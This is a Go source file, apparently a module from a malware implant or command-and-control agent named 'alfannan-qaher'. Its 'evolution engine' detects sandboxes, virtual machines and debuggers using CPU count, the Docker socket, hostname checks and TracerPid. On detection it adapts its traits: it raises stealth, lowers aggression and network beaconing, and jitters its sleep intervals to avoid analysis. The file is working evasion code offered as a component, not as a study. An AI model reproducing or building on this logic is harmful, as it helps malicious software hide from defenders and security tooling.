package core

import (
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"net"
	"os"
	"runtime"
	"sync"
	"time"
)

// ─── Evolutionary Engine ───────────────────────────────────────
// يتكيف ذاتياً مع البيئة - يغير سلوكه بناءً على التحليل البيئي

type EvolutionEngine struct {
	mu          sync.RWMutex
	generation  int
	species     string
	traits      map[string]float64
	fitness     float64
	envSignals  EnvironmentSignals
	running     bool
	stopCh      chan struct{}
	mutationRate float64
}

type EnvironmentSignals struct {
	IsVM             bool
	IsDebugger       bool
	IsSandbox        bool
	CPUCount         int
	TotalRAM         int64
	UptimeSeconds    int64
	NetworkAvailable bool
	HasGUI           bool
	Language         string
}

var GlobalEvolution *EvolutionEngine

func InitEvolutionEngine() *EvolutionEngine {
	e := &EvolutionEngine{
		generation:   0,
		species:      "alfannan-qaher",
		traits:       make(map[string]float64),
		mutationRate: 0.15,
		stopCh:       make(chan struct{}),
	}
	e.initTraits()
	GlobalEvolution = e
	return e
}

func (ee *EvolutionEngine) initTraits() {
	ee.traits["stealth"] = 0.7
	ee.traits["aggression"] = 0.5
	ee.traits["noise"] = 0.3
	ee.traits["sleep_min_ms"] = 100
	ee.traits["sleep_max_ms"] = 5000
	ee.traits["heartbeat_jitter"] = 0.2
	ee.traits["network_freq"] = 0.5
	ee.traits["memory_footprint"] = 0.3
}

func (ee *EvolutionEngine) Start() {
	ee.mu.Lock()
	defer ee.mu.Unlock()
	if ee.running {
		return
	}
	ee.running = true
	ee.collectEnvironmentSignals()
	go ee.loop()
}

func (ee *EvolutionEngine) loop() {
	ticker := time.NewTicker(3 * time.Minute)
	defer ticker.Stop()
	for {
		select {
		case <-ee.stopCh:
			return
		case <-ticker.C:
			ee.evolve()
		}
	}
}

func (ee *EvolutionEngine) collectEnvironmentSignals() {
	sigs := EnvironmentSignals{}

	sigs.CPUCount = runtime.NumCPU()
	if sigs.CPUCount <= 2 {
		sigs.IsSandbox = true
	}

	var mem runtime.MemStats
	runtime.ReadMemStats(&mem)
	sigs.TotalRAM = int64(mem.TotalAlloc)

	if _, err := os.Stat("/var/run/docker.sock"); err == nil {
		sigs.IsVM = true
	}

	if hostname, err := os.Hostname(); err == nil {
		if len(hostname) <= 4 || hostname == "sandbox" || hostname == "test" {
			sigs.IsSandbox = true
		}
	}

	sigs.NetworkAvailable = checkNetwork()
	sigs.HasGUI = os.Getenv("DISPLAY") != "" || os.Getenv("WAYLAND_DISPLAY") != ""

	tracerPid := readTracerPid()
	if tracerPid > 0 {
		sigs.IsDebugger = true
	}

	ee.mu.Lock()
	ee.envSignals = sigs
	ee.mu.Unlock()
}

func (ee *EvolutionEngine) evolve() {
	ee.mu.Lock()
	defer ee.mu.Unlock()

	ee.generation++
	oldFitness := ee.fitness
	ee.calculateFitness()

	improvement := ee.fitness - oldFitness

	if improvement > 0 {
		ee.mutationRate *= 0.95
	} else {
		ee.mutationRate *= 1.1
	}

	if ee.mutationRate < 0.01 {
		ee.mutationRate = 0.01
	}
	if ee.mutationRate > 0.5 {
		ee.mutationRate = 0.5
	}

	ee.mutateTraits()
	ee.applyEnvironmentAdaptation()
}

func (ee *EvolutionEngine) calculateFitness() {
	fitness := 0.0

	switch {
	case ee.envSignals.IsVM || ee.envSignals.IsSandbox:
		fitness += 0.5
		if ee.traits["stealth"] > 0.8 {
			fitness += 0.3
		}
		if ee.traits["aggression"] < 0.3 {
			fitness += 0.2
		}
	case ee.envSignals.IsDebugger:
		fitness += 1.0
		if ee.traits["stealth"] > 0.9 {
			fitness += 0.5
		}
		if ee.traits["sleep_min_ms"] > 500 {
			fitness += 0.3
		}
	default:
		if ee.traits["stealth"] > 0.5 {
			fitness += 0.2
		}
		if ee.traits["network_freq"] > 0.3 {
			fitness += 0.2
		}
	}

	if ee.envSignals.CPUCount <= 2 {
		if ee.traits["memory_footprint"] < 0.3 {
			fitness += 0.3
		}
	}

	ee.fitness = fitness
}

func (ee *EvolutionEngine) mutateTraits() {
	for trait := range ee.traits {
		var buf [4]byte
		rand.Read(buf[:])
		mutation := (float64(binary.BigEndian.Uint32(buf[:])%200) - 100) / 100.0
		mutation *= ee.mutationRate

		switch trait {
		case "stealth", "aggression", "noise", "network_freq", "memory_footprint":
			ee.traits[trait] += mutation
			if ee.traits[trait] < 0 {
				ee.traits[trait] = 0
			}
			if ee.traits[trait] > 1 {
				ee.traits[trait] = 1
			}
		case "sleep_min_ms", "sleep_max_ms":
			delta := mutation * 1000
			ee.traits[trait] += delta
			if ee.traits["sleep_min_ms"] < 10 {
				ee.traits["sleep_min_ms"] = 10
			}
			if ee.traits["sleep_max_ms"] < ee.traits["sleep_min_ms"]+100 {
				ee.traits["sleep_max_ms"] = ee.traits["sleep_min_ms"] + 100
			}
			if ee.traits["sleep_max_ms"] > 30000 {
				ee.traits["sleep_max_ms"] = 30000
			}
		case "heartbeat_jitter":
			ee.traits[trait] += mutation * 0.1
			if ee.traits[trait] < 0 {
				ee.traits[trait] = 0
			}
			if ee.traits[trait] > 0.8 {
				ee.traits[trait] = 0.8
			}
		}
	}
}

func (ee *EvolutionEngine) applyEnvironmentAdaptation() {
	switch {
	case ee.envSignals.IsVM || ee.envSignals.IsSandbox:
		ee.traits["stealth"] = maxF(ee.traits["stealth"], 0.85)
		ee.traits["aggression"] = minF(ee.traits["aggression"], 0.2)
		ee.traits["noise"] = minF(ee.traits["noise"], 0.1)
		ee.traits["sleep_min_ms"] = maxF(ee.traits["sleep_min_ms"], 500)
		ee.traits["sleep_max_ms"] = maxF(ee.traits["sleep_max_ms"], 10000)
		ee.traits["network_freq"] = minF(ee.traits["network_freq"], 0.1)

	case ee.envSignals.IsDebugger:
		ee.traits["stealth"] = maxF(ee.traits["stealth"], 0.95)
		ee.traits["aggression"] = 0
		ee.traits["sleep_min_ms"] = maxF(ee.traits["sleep_min_ms"], 2000)

	default:
		if ee.traits["stealth"] < 0.3 {
			ee.traits["stealth"] = 0.3
		}
	}
}

func (ee *EvolutionEngine) GetTrait(name string) float64 {
	ee.mu.RLock()
	defer ee.mu.RUnlock()
	return ee.traits[name]
}

func (ee *EvolutionEngine) GetGeneration() int {
	ee.mu.RLock()
	defer ee.mu.RUnlock()
	return ee.generation
}

func (ee *EvolutionEngine) GetFitness() float64 {
	ee.mu.RLock()
	defer ee.mu.RUnlock()
	return ee.fitness
}

func (ee *EvolutionEngine) GetStats() map[string]interface{} {
	ee.mu.RLock()
	defer ee.mu.RUnlock()
	return map[string]interface{}{
		"generation":  ee.generation,
		"species":     ee.species,
		"fitness":     ee.fitness,
		"mutation_r":  ee.mutationRate,
		"traits":      ee.traits,
		"environment": ee.envSignals,
	}
}

func (ee *EvolutionEngine) AdaptiveSleep() {
	minS := ee.GetTrait("sleep_min_ms")
	maxS := ee.GetTrait("sleep_max_ms")
	diff := int(maxS - minS)
	var b [1]byte
	rand.Read(b[:])
	delay := int(minS) + (int(b[0]) % (diff + 1))
	time.Sleep(time.Duration(delay) * time.Millisecond)
}

func (ee *EvolutionEngine) ShouldBeAggressive() bool {
	return ee.GetTrait("aggression") > 0.6
}

func (ee *EvolutionEngine) ShouldBeStealth() bool {
	return ee.GetTrait("stealth") > 0.7
}

func checkNetwork() bool {
	interfaces, err := net.Interfaces()
	if err != nil {
		return false
	}
	for _, iface := range interfaces {
		if iface.Flags&net.FlagUp == 0 {
			continue
		}
		if iface.Flags&net.FlagLoopback != 0 {
			continue
		}
		addrs, err := iface.Addrs()
		if err != nil {
			continue
		}
		for _, addr := range addrs {
			ip := addr.(*net.IPNet).IP
			if ip.IsGlobalUnicast() && !ip.IsPrivate() {
				return true
			}
		}
	}
	return false
}

func readTracerPid() int {
	data, err := os.ReadFile("/proc/self/status")
	if err != nil {
		return 0
	}
	var tracerPid int
	fmt.Sscanf(string(data), "TracerPid: %d", &tracerPid)
	_ = data
	for i := 0; i < len(data)-12; i++ {
		if string(data[i:i+11]) == "TracerPid:\t" {
			fmt.Sscanf(string(data[i+11:]), "%d", &tracerPid)
			break
		}
	}
	return tracerPid
}

func maxF(a, b float64) float64 {
	if a > b {
		return a
	}
	return b
}

func minF(a, b float64) float64 {
	if a < b {
		return a
	}
	return b
}

var _ = os.Stderr
